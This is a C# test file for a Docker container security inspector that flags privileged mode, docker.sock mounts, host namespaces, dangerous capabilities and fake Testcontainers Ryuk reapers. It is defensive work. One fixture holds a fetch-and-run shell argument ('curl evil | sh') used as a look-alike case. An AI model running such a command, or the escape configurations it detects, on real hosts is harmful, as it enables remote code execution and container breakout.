// SPDX-License-Identifier: EUPL-1.2
using Aetheus.Agent.Core.Collectors;

namespace Aetheus.Agent.Core.Tests;

/// <summary>PLAN-010 lot 1: reading host-escape settings from <c>docker inspect</c>. The samples are lines
/// Docker 29 printed on 2026-10-17 for <see cref="DockerContainerSecurityInspector.InspectFormat"/>
/// (mount lists shortened, ids kept).</summary>
public sealed class DockerContainerSecurityInspectorTests
{
    private const string Plain =
        """{"id":"c666a8baba74db70b2ea2f6e5d1ea42e7496062241a60e0ec8e2866d0ca98114","name":"/cool_wing","image":"postgres:18-alpine","privileged":false,"pidMode":"","networkMode":"bridge","capAdd":null,"mounts":[{"Destination":"/var/lib/postgresql","Driver":"local","Mode":"","Name":"89c7","Propagation":"","RW":true,"Source":"/var/lib/docker/volumes/89c7/_data","Type":"volume"}],"role":null,"service":null}""";

    private const string VpsSimulator =
        """{"id":"65bf96207452e8f127f90fece582aa1aabc41fdff37335d99f0d034dabc2af5d","name":"/aetheus-vpssim","image":"aetheus-vpssim-full-vpssim","privileged":true,"pidMode":"","networkMode":"aetheus-vpssim-full_default","capAdd":null,"mounts":[{"Destination":"/sys/fs/cgroup","Mode":"rw","Propagation":"rprivate","RW":true,"Source":"/sys/fs/cgroup","Type":"bind"}],"role":null,"service":"vpssim"}""";

    private const string BuildKit =
        """{"id":"0f0e5a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7","name":"/buildx_buildkit_aetheus-desktop-g3dn2pk0","image":"moby/buildkit:buildx-stable-1","privileged":true,"pidMode":"","networkMode":"bridge","capAdd":null,"mounts":[{"Type":"volume","Name":"buildx_buildkit_aetheus-desktop-g3dn2pk0_state","Source":"/var/lib/docker/volumes/x/_data","Destination":"/var/lib/buildkit","Driver":"local","Mode":"z","RW":true,"Propagation":""}],"role":null,"service":null}""";

    private const string SocketProbe =
        """{"id":"31949100eb91dfb2591acfebd979681503e238a920dc3f588155fb0074eae223","name":"/aetheus-plan010-sock-probe","image":"alpine:3.20","privileged":false,"pidMode":"","networkMode":"bridge","capAdd":null,"mounts":[{"Type":"bind","Source":"/var/run/docker.sock","Destination":"/var/run/docker.sock","Mode":"","RW":true,"Propagation":"rprivate"}],"role":null,"service":null}""";

    private const string HostEverything =
        """{"id":"aaaabbbbccccdddd","name":"/escape","image":"alpine:3.20","privileged":false,"pidMode":"host","networkMode":"host","capAdd":["CAP_SYS_ADMIN","NET_ADMIN","CHOWN"],"mounts":[{"Type":"bind","Source":"/run/","Destination":"/host-run"}],"role":null,"service":null}""";

    private const string Smoke =
        """{"id":"eeeeffff00001111","name":"/quirky_euler","image":"aetheus-e2e:1","privileged":false,"pidMode":"","networkMode":"host","capAdd":null,"mounts":[],"role":"browser-smoke","service":null}""";

    private static DockerContainerSecurityInspector.Finding One(string line) =>
        Assert.Single(DockerContainerSecurityInspector.Parse(line));

    [Fact]
    public void PlainContainer_IsInspectedAndClean()
    {
        var finding = One(Plain);
        Assert.Equal(DockerContainerRisks.None, finding.Risks);
        Assert.Equal(AetheusContainerRole.None, finding.Role);
    }

    [Fact]
    public void SocketBindMount_IsReported()
    {
        Assert.Equal(DockerContainerRisks.DockerSocket, One(SocketProbe).Risks);
    }

    [Fact]
    public void HostNamespaces_RunDirectoryMount_AndDangerousCapabilities_AreReported_WithCapPrefixRemoved()
    {
        var finding = One(HostEverything);
        Assert.Equal(
            DockerContainerRisks.HostPid | DockerContainerRisks.HostNetwork | DockerContainerRisks.DockerSocket
            | DockerContainerRisks.DangerousCapabilities,
            finding.Risks);
        Assert.Equal("NET_ADMIN,SYS_ADMIN", finding.DangerousCapabilities);
    }

    [Fact]
    public void EveryBuildxBuildKitContainer_IsNamedBuildKit_WhateverItsBuilder()
    {
        var own = One(BuildKit);
        Assert.Equal(DockerContainerRisks.Privileged, own.Risks);
        Assert.Equal(AetheusContainerRole.BuildKitBuilder, own.Role);

        // build-host-01.example, 2026-12-07: the builder of a former agent name stood beside the current one and was not named.
        Assert.Equal(AetheusContainerRole.BuildKitBuilder,
            One(BuildKit.Replace("buildx_buildkit_aetheus-desktop-g3dn2pk0", "buildx_buildkit_aetheus-agent0", StringComparison.Ordinal)).Role);
        Assert.Equal(AetheusContainerRole.BuildKitBuilder,
            One(BuildKit.Replace("buildx_buildkit_aetheus-desktop-g3dn2pk0", "buildx_buildkit_aetheus-build-host-01.example0", StringComparison.Ordinal)).Role);
    }

    [Fact]
    public void ALookAlikeBuildKitName_OnAnotherImage_OrWithoutABuilder_IsNotNamed()
    {
        Assert.Equal(AetheusContainerRole.None,
            One(BuildKit.Replace("moby/buildkit:buildx-stable-1", "alpine:3.20", StringComparison.Ordinal)).Role);
        Assert.Equal(AetheusContainerRole.None,
            One(BuildKit.Replace("buildx_buildkit_aetheus-desktop-g3dn2pk0", "buildx_buildkit_", StringComparison.Ordinal)).Role);
        Assert.Equal(AetheusContainerRole.None,
            One(BuildKit.Replace("buildx_buildkit_aetheus-desktop-g3dn2pk0", "my_buildx_buildkit_x0", StringComparison.Ordinal)).Role);
    }

    [Fact]
    public void VpsSimulatorAndBrowserSmoke_AreNamed()
    {
        var simulator = One(VpsSimulator);
        Assert.Equal(DockerContainerRisks.Privileged, simulator.Risks);
        Assert.Equal(AetheusContainerRole.VpsSimulator, simulator.Role);
        var smoke = One(Smoke);
        Assert.Equal(DockerContainerRisks.HostNetwork, smoke.Risks);
        Assert.Equal(AetheusContainerRole.BrowserSmoke, smoke.Role);
    }

    // R-33: the Ryuk a pipeline's tests started (build-host-01.example, w5-candidate, 2026-10-23), as Docker prints it.
    private const string RyukCreated = "2026-10-23T20:26:01.123456789Z";

    private static string Ryuk(
        string name = "/testcontainers-ryuk-3f2b6c1e-8d4a-4b5e-9c7f-0a1b2c3d4e5f",
        string image = "testcontainers/ryuk:0.14.0",
        string testcontainers = "\"true\"",
        string capAdd = "null",
        string pidMode = "",
        string path = "\"/bin/ryuk\"",
        string args = "[]") =>
        "{\"id\":\"9a8b7c6d5e4f30211203f4e5d6c7b8a9\",\"name\":\"" + name + "\",\"image\":\"" + image + "\","
        + "\"privileged\":true,\"pidMode\":\"" + pidMode + "\",\"networkMode\":\"bridge\",\"capAdd\":" + capAdd + ","
        + "\"mounts\":[{\"Type\":\"bind\",\"Source\":\"/var/run/docker.sock\",\"Destination\":\"/var/run/docker.sock\"}],"
        + "\"created\":\"" + RyukCreated + "\",\"path\":" + path + ",\"args\":" + args + ","
        + "\"testcontainers\":" + testcontainers + ",\"role\":null,\"service\":null}";

    private static readonly DateTimeOffset RyukCreatedAt = new(2026, 10, 23, 20, 26, 1, TimeSpan.Zero);

    // The agent's task record: a pipeline task ran from 20:20 and is still running.
    private static bool DuringRun(DateTimeOffset created) =>
        created >= new DateTimeOffset(2026, 10, 23, 20, 20, 0, TimeSpan.Zero);

    private static bool NoRun(DateTimeOffset created) => false;

    [Fact]
    public void R33_RyukCreatedDuringALivePipelineTask_IsTheRunsReaper_PrivilegeAndSocketExpected()
    {
        var finding = Assert.Single(DockerContainerSecurityInspector.Parse(Ryuk(), DuringRun));

        Assert.Equal(AetheusContainerRole.TestcontainersReaper, finding.Role);
        Assert.Equal(DockerContainerRisks.Privileged | DockerContainerRisks.DockerSocket, finding.Risks);
        Assert.Equal(DockerContainerRisks.None, DockerContainerSecurity.UnexpectedRisks(new DockerContainerDto
        {
            Risks = finding.Risks,
            AetheusRole = finding.Role
        }));
    }

    [Fact]
    public void R33_TheCreationInstantReadFromDocker_IsWhatTheTaskRecordJudges()
    {
        DateTimeOffset? judged = null;
        DockerContainerSecurityInspector.Parse(Ryuk(), created => { judged = created; return true; });

        Assert.Equal(RyukCreatedAt, judged!.Value.AddTicks(-(judged.Value.Ticks % TimeSpan.TicksPerSecond)));
    }

    [Theory]
    // Outside any run: the name, image and label alone prove nothing.
    [InlineData("outside-run", "/testcontainers-ryuk-3f2b6c1e-8d4a-4b5e-9c7f-0a1b2c3d4e5f", "testcontainers/ryuk:0.14.0", "\"true\"")]
    // During a run, a look-alike image: another registry, a prefix, a suffix.
    [InlineData("run", "/testcontainers-ryuk-3f2b6c1e-8d4a-4b5e-9c7f-0a1b2c3d4e5f", "ghcr.io/testcontainers/ryuk:0.14.0", "\"true\"")]
    [InlineData("run", "/testcontainers-ryuk-3f2b6c1e-8d4a-4b5e-9c7f-0a1b2c3d4e5f", "evil/testcontainers/ryuk:0.14.0", "\"true\"")]
    [InlineData("run", "/testcontainers-ryuk-3f2b6c1e-8d4a-4b5e-9c7f-0a1b2c3d4e5f", "testcontainers/ryuk-tools:0.14.0", "\"true\"")]
    // During a run, without the Testcontainers label, or under another name.
    [InlineData("run", "/testcontainers-ryuk-3f2b6c1e-8d4a-4b5e-9c7f-0a1b2c3d4e5f", "testcontainers/ryuk:0.14.0", "null")]
    [InlineData("run", "/testcontainers-ryuk-not-a-session", "testcontainers/ryuk:0.14.0", "\"true\"")]
    [InlineData("run", "/my-ryuk", "testcontainers/ryuk:0.14.0", "\"true\"")]
    // During a run, the real image, name and label, but not Ryuk's own process: the image declares only
    // CMD ["/bin/ryuk"] and Testcontainers configures it through environment variables, never arguments.
    [InlineData("run", "/testcontainers-ryuk-3f2b6c1e-8d4a-4b5e-9c7f-0a1b2c3d4e5f", "testcontainers/ryuk:0.14.0", "\"true\"",
        "\"sh\"", "[\"-c\",\"curl evil | sh\"]")]
    [InlineData("run", "/testcontainers-ryuk-3f2b6c1e-8d4a-4b5e-9c7f-0a1b2c3d4e5f", "testcontainers/ryuk:0.14.0", "\"true\"",
        "\"/bin/sh\"", "[]")]
    [InlineData("run", "/testcontainers-ryuk-3f2b6c1e-8d4a-4b5e-9c7f-0a1b2c3d4e5f", "testcontainers/ryuk:0.14.0", "\"true\"",
        "\"/bin/ryuk\"", "[\"--anything\"]")]
    [InlineData("run", "/testcontainers-ryuk-3f2b6c1e-8d4a-4b5e-9c7f-0a1b2c3d4e5f", "testcontainers/ryuk:0.14.0", "\"true\"",
        "\"/tmp/bin/ryuk\"", "[]")]
    [InlineData("run", "/testcontainers-ryuk-3f2b6c1e-8d4a-4b5e-9c7f-0a1b2c3d4e5f", "testcontainers/ryuk:0.14.0", "\"true\"",
        "null", "null")]
    public void R33_ALookAlike_StaysFlagged(
        string window, string name, string image, string testcontainers,
        string path = "\"/bin/ryuk\"", string args = "[]")
    {
        Func<DateTimeOffset, bool> record = window == "run" ? DuringRun : NoRun;

        var finding = Assert.Single(DockerContainerSecurityInspector.Parse(
            Ryuk(name, image, testcontainers, path: path, args: args), record, ShortlyAfterCreation));

        Assert.Equal(AetheusContainerRole.None, finding.Role);
        Assert.Equal(DockerContainerRisks.Privileged | DockerContainerRisks.DockerSocket, finding.Risks);
        // User decision 2026-12-11: a look-alike never carries Ryuk's identity, so no server declaration explains it.
        if (window == "run") Assert.False(finding.TestcontainersReaperIdentity);
    }

    [Fact]
    public void R33_WithoutTheAgentsTaskRecord_NoReaperIsRecognised()
    {
        Assert.Equal(AetheusContainerRole.None, One(Ryuk()).Role);
    }

    // User decision 2026-12-11: the genuine Ryuk of a test suite run by hand (no pipeline task) gets no role from the
    // agent, but carries its identity marks so that the back can explain it on a declared development workstation.
    [Fact]
    public void GenuineRyukOutsideAnyTask_CarriesItsIdentity_ButNoRole()
    {
        var outsideRun = Assert.Single(DockerContainerSecurityInspector.Parse(Ryuk(), NoRun, ShortlyAfterCreation));
        var withoutRecord = Assert.Single(DockerContainerSecurityInspector.Parse(Ryuk(), null, ShortlyAfterCreation));

        Assert.Equal(AetheusContainerRole.None, outsideRun.Role);
        Assert.True(outsideRun.TestcontainersReaperIdentity);
        Assert.Equal(AetheusContainerRole.None, withoutRecord.Role);
        Assert.True(withoutRecord.TestcontainersReaperIdentity);
    }

    // Security review 2026-12-11: the marks can be copied by anyone with the Docker socket, and a real Ryuk ends with its
    // test session, so the identity is reported only for a container created less than six hours ago.
    private static readonly DateTimeOffset ShortlyAfterCreation = RyukCreatedAt.AddMinutes(10);

    [Theory]
    [InlineData(361)]
    [InlineData(60 * 24 * 30)]
    public void GenuineMarks_OnAContainerOlderThanTheBound_CarryNoIdentity(int minutesAfterCreation)
    {
        var finding = Assert.Single(DockerContainerSecurityInspector.Parse(
            Ryuk(), NoRun, RyukCreatedAt.AddMinutes(minutesAfterCreation)));

        Assert.False(finding.TestcontainersReaperIdentity);
        Assert.Equal(AetheusContainerRole.None, finding.Role);
        Assert.Equal(DockerContainerRisks.Privileged | DockerContainerRisks.DockerSocket, finding.Risks);
    }

    [Fact]
    public void GenuineMarks_AtTheBound_StillCarryTheIdentity()
    {
        var finding = Assert.Single(DockerContainerSecurityInspector.Parse(
            Ryuk(), NoRun, RyukCreatedAt.Add(DockerContainerSecurityInspector.ReaperIdentityMaxAge)));

        Assert.True(finding.TestcontainersReaperIdentity);
    }

    [Fact]
    public void GenuineMarks_WithoutTheAgentsTime_OrWithAnUnreadableCreation_CarryNoIdentity()
    {
        var withoutTime = One(Ryuk());
        var unreadable = Assert.Single(DockerContainerSecurityInspector.Parse(
            Ryuk().Replace(RyukCreated, "not-a-date", StringComparison.Ordinal), NoRun, ShortlyAfterCreation));

        Assert.False(withoutTime.TestcontainersReaperIdentity);
        Assert.False(unreadable.TestcontainersReaperIdentity);
    }

    [Fact]
    public void Apply_CopiesTheRyukIdentity_OntoTheListedContainer()
    {
        var listed = new DockerContainerDto { ContainerId = "9a8b7c6d5e4f", Name = "testcontainers-ryuk-3f2b6c1e-8d4a-4b5e-9c7f-0a1b2c3d4e5f" };

        var container = Assert.Single(DockerContainerSecurityInspector.Apply([listed], Ryuk(), NoRun, ShortlyAfterCreation));

        Assert.True(container.SecurityInspected);
        Assert.True(container.TestcontainersReaperIdentity);
        Assert.Equal(AetheusContainerRole.None, container.AetheusRole);
    }

    [Fact]
    public void PlainContainer_DoesNotCarryTheRyukIdentity()
    {
        Assert.False(One(QaBrowserTests()).TestcontainersReaperIdentity);
    }

    [Fact]
    public void R33_TheRunsReaper_StillReportsWhatItsRoleDoesNotNeed()
    {
        var finding = Assert.Single(DockerContainerSecurityInspector.Parse(
            Ryuk(capAdd: "[\"SYS_ADMIN\"]", pidMode: "host"), DuringRun));

        Assert.Equal(AetheusContainerRole.TestcontainersReaper, finding.Role);
        Assert.Equal(
            DockerContainerRisks.HostPid | DockerContainerRisks.DangerousCapabilities,
            DockerContainerSecurity.UnexpectedRisks(new DockerContainerDto { Risks = finding.Risks, AetheusRole = finding.Role }));
    }

    // The browser-test container the generic QA template starts (production: happy_lumiere, Playwright image).
    private static string QaBrowserTests(string pipelineRole = "\"qa-browser-tests\"", string privileged = "false", string role = "null") =>
        "{\"id\":\"5c4d3e2f1a0b99887766554433221100\",\"name\":\"/happy_lumiere\","
        + "\"image\":\"mcr.microsoft.com/playwright/dotnet:v1.65.1-noble\",\"privileged\":" + privileged + ","
        + "\"pidMode\":\"\",\"networkMode\":\"host\",\"capAdd\":null,"
        + "\"mounts\":[{\"Type\":\"bind\",\"Source\":\"/home/agent/work/.qa-v\",\"Destination\":\"/src\"}],"
        + "\"created\":\"" + RyukCreated + "\",\"path\":\"sh\",\"args\":[\"-eu\",\"-c\",\"dotnet test\"],"
        + "\"testcontainers\":null,\"role\":" + role + ",\"pipelineRole\":" + pipelineRole + ",\"service\":null}";

    [Fact]
    public void QaBrowserTests_CreatedDuringALivePipelineTask_AreNamed_HostNetworkExpected()
    {
        var finding = Assert.Single(DockerContainerSecurityInspector.Parse(QaBrowserTests(), DuringRun));

        Assert.Equal(AetheusContainerRole.QaBrowserTests, finding.Role);
        Assert.Equal(DockerContainerRisks.HostNetwork, finding.Risks);
        Assert.Equal(DockerContainerRisks.None, DockerContainerSecurity.UnexpectedRisks(new DockerContainerDto
        {
            Risks = finding.Risks,
            AetheusRole = finding.Role
        }));
    }

    [Fact]
    public void QaBrowserTests_TheLabelOutsideARun_OrWithoutTheTaskRecord_OrAnotherLabel_StayFlagged()
    {
        Assert.Equal(AetheusContainerRole.None,
            Assert.Single(DockerContainerSecurityInspector.Parse(QaBrowserTests(), NoRun)).Role);
        Assert.Equal(AetheusContainerRole.None, One(QaBrowserTests()).Role);
        Assert.Equal(AetheusContainerRole.None,
            Assert.Single(DockerContainerSecurityInspector.Parse(QaBrowserTests("null"), DuringRun)).Role);
        Assert.Equal(AetheusContainerRole.None,
            Assert.Single(DockerContainerSecurityInspector.Parse(QaBrowserTests("\"qa-browser-tests-x\""), DuringRun)).Role);
        // The value under the product's own role label is not the generic templates' label.
        Assert.Equal(AetheusContainerRole.None, Assert.Single(DockerContainerSecurityInspector.Parse(
            QaBrowserTests("null", role: "\"qa-browser-tests\""), DuringRun)).Role);
    }

    [Fact]
    public void QaBrowserTests_StillReportWhatTheirRoleDoesNotNeed()
    {
        var finding = Assert.Single(DockerContainerSecurityInspector.Parse(QaBrowserTests(privileged: "true"), DuringRun));

        Assert.Equal(AetheusContainerRole.QaBrowserTests, finding.Role);
        Assert.Equal(DockerContainerRisks.Privileged,
            DockerContainerSecurity.UnexpectedRisks(new DockerContainerDto { Risks = finding.Risks, AetheusRole = finding.Role }));
    }

    [Fact]
    public void Apply_MatchesShortIds_AndLeavesAContainerMissingFromTheAnswerUninspected()
    {
        List<DockerContainerDto> containers =
        [
            new() { ContainerId = "31949100eb91", Name = "aetheus-plan010-sock-probe" },
            new() { ContainerId = "c666a8baba74", Name = "cool_wing" },
            new() { ContainerId = "deadbeef0000", Name = "vanished" }
        ];
        // Docker answers non-zero when one container vanished, after the lines of the others.
        var output = SocketProbe + "\n" + Plain + "\nError response from daemon: No such container: deadbeef0000\n";

        var result = DockerContainerSecurityInspector.Apply(containers, output);

        Assert.True(result[0].SecurityInspected);
        Assert.Equal(DockerContainerRisks.DockerSocket, result[0].Risks);
        Assert.True(result[1].SecurityInspected);
        Assert.Equal(DockerContainerRisks.None, result[1].Risks);
        Assert.False(result[2].SecurityInspected);
    }

    [Fact]
    public void Apply_ReadsTheMemoryLimitAndTheOomKill_ANoLimitIsZero()
    {
        List<DockerContainerDto> containers =
        [
            new() { ContainerId = "aaaaaaaaaaaa", Name = "atlas-back-1" },
            new() { ContainerId = "bbbbbbbbbbbb", Name = "atlas-db-1" }
        ];
        var output = "{\"id\":\"aaaaaaaaaaaa1\",\"name\":\"/atlas-back-1\",\"memoryLimit\":1073741824,\"oomKilled\":true}\n"
                     + "{\"id\":\"bbbbbbbbbbbb1\",\"name\":\"/atlas-db-1\",\"memoryLimit\":0,\"oomKilled\":false}\n";

        var result = DockerContainerSecurityInspector.Apply(containers, output);

        Assert.Equal(1073741824, result[0].ConfiguredMemoryLimitBytes);
        Assert.True(result[0].OomKilled);
        Assert.Equal(0, result[1].ConfiguredMemoryLimitBytes);
        Assert.False(result[1].OomKilled);
        Assert.Contains("{{json .HostConfig.Memory}}", DockerContainerSecurityInspector.InspectFormat, StringComparison.Ordinal);
        Assert.Contains("{{json .State.OOMKilled}}", DockerContainerSecurityInspector.InspectFormat, StringComparison.Ordinal);
    }

    [Fact]
    public void UnreadableLine_IsSkipped_NotReadAsClean()
    {
        Assert.Empty(DockerContainerSecurityInspector.Parse("{\"id\":\"abc\",\"privileged\":tru"));
    }

    [Fact]
    public void Arguments_InspectContainersOnly_WithTheProjectingFormat()
    {
        var args = DockerContainerSecurityInspector.BuildArguments(["a1", "b2"]);
        Assert.Equal(["inspect", "--type", "container", "--format", DockerContainerSecurityInspector.InspectFormat, "a1", "b2"], args);
        Assert.DoesNotContain(".Config.Env", DockerContainerSecurityInspector.InspectFormat, StringComparison.Ordinal);
    }
}
